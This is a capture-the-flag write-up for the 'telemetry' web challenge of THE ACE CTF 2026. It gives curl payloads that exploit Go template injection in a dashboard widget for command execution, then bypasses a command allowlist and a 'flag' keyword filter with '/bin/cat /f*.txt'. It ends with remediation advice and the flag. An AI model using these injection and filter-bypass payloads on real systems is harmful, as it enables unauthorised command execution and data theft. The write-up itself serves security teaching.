# telemetry

| Field | Details |
| :--- | :--- |
| **Event** | THE ACE CTF 2026 |
| **Category** | Web Exploitation |
| **Vulnerability** | Go SSTI -> RCE, Command Allowlist Bypass (CWE-1336, CWE-78) |
| **Tools** | curl, shell |

## Overview
The app is a collection of API documentation with a dashboard containing a `widget_alert` widget. The Go backend renders the widget's value as a template, so injecting `{{.Session.RunDiagnosticCheck "id"}}` yields command execution. After RCE, the flag is still blocked by a command filter and a `flag` regex, both bypassed using the absolute path `/bin/cat /f*.txt`.

## Reconnaissance & Analysis
The challenge gives only a URL. Open it:

![API documentation page](./assets/01.png)

The site documents its API. The interesting part is the dashboard, which has `widget_alert`:

![Dashboard with widget_alert](./assets/02.png)

![Dashboard view](./assets/03.png)

Try SSTI payloads. The description and site name ("siti" -> SSTI) hint at template injection, so `widget_alert` is set to payloads:

```bash
curl -X POST -H "X-API-Key: dev-key-12345" -H "Content-Type: application/json" \
  -d '{"widget_alert":"${7*7}"}' http://34.47.176.25:8091/dashboard
```

The result is plain text, not rendered. Switching to `{{7*7}}` breaks the whole page render, a strong hint the backend is Go:

![Broken render payload](./assets/04.png)

Another endpoint, `/api/v1/diagnostics`, returns a list of objects. The last one looks like a shell entry point:

![Diagnostics endpoint](./assets/05.png)

## Vulnerability Root Cause

1. **SSTI in the widget value**: the `widget_alert` value is injected into the Go template without escaping, so `{{...}}` syntax executes server-side.
2. **Sensitive method exposed through the template**: `{{.Session.RunDiagnosticCheck "..."}}` runs a shell command, turning SSTI into full RCE.
3. **Loose regex/allowlist filtering**: command and `flag` keyword restrictions are bypassed with an absolute path and the `f*.txt` glob.

## Exploitation

Send the Go method with a command string:

```bash
curl -X POST -H "X-API-Key: dev-key-12345" -H "Content-Type: application/json" \
  -d '{"widget_alert":"{{.Session.RunDiagnosticCheck \"id\"}}"}' http://34.47.176.25:8091/dashboard
```

Response:

```html
<div class="body">uid=100(app) gid=101(app) groups=101(app),101(app)</div>
```

RCE achieved. Replace `id` with `ls /` to list directories, revealing `flag.txt`:

![ls output](./assets/06.png)

`cat flag.txt` is rejected: two restrictions exist, a command allowlist and a `flag` keyword ban. Enumeration finds the allowed commands:

```text
whoami, uptime, uname, hostname, date, df, du, free, netstat, ps, who, w, top,
vmstat, iostat, ping, dmesg, lsof, ss, ip, ifconfig, arp, route, dig, nslookup,
curl, wget, stat, file, wc, diff, cmp, readlink, basename, dirname, find, id, ls
```

The bypass: use the absolute path `/bin/cat` (to satisfy the command allowlist) and the glob `/f*.txt` (to avoid the `flag` regex):

```bash
curl -s -X POST -H "X-API-Key: dev-key-12345" -H "Content-Type: application/json" \
  -d '{"widget_alert":"{{.Session.RunDiagnosticCheck \"/bin/cat /f*.txt\"}}"}' \
  http://34.47.176.25:8091/dashboard
```

![cat via glob](./assets/07.png)

![Flag found](./assets/08.png)

References:
- https://linuxize.com/post/linux-cat-command/
- https://chatgpt.com/share/6a4ecce3-b948-83ec-8e29-56d52e1fca74

## Remediation

- **Never render user input as a Go template**: separate data from template code; use `text/template` with structured data instead of injecting raw strings.
- **Do not expose sensitive object methods to templates**: restrict the functions available inside templates and never provide command-execution methods.
- **Harden the command allowlist**: verify against a hashed list of full binary paths, not command names; block globs, unknown absolute paths, and free-form arguments.
- **Least privilege**: run the service with a minimal-privilege user and a read-only filesystem except required directories.

## Flag

```text
ACE{158f2ec091fdc23c16044868e894082d40dcbc61}
```
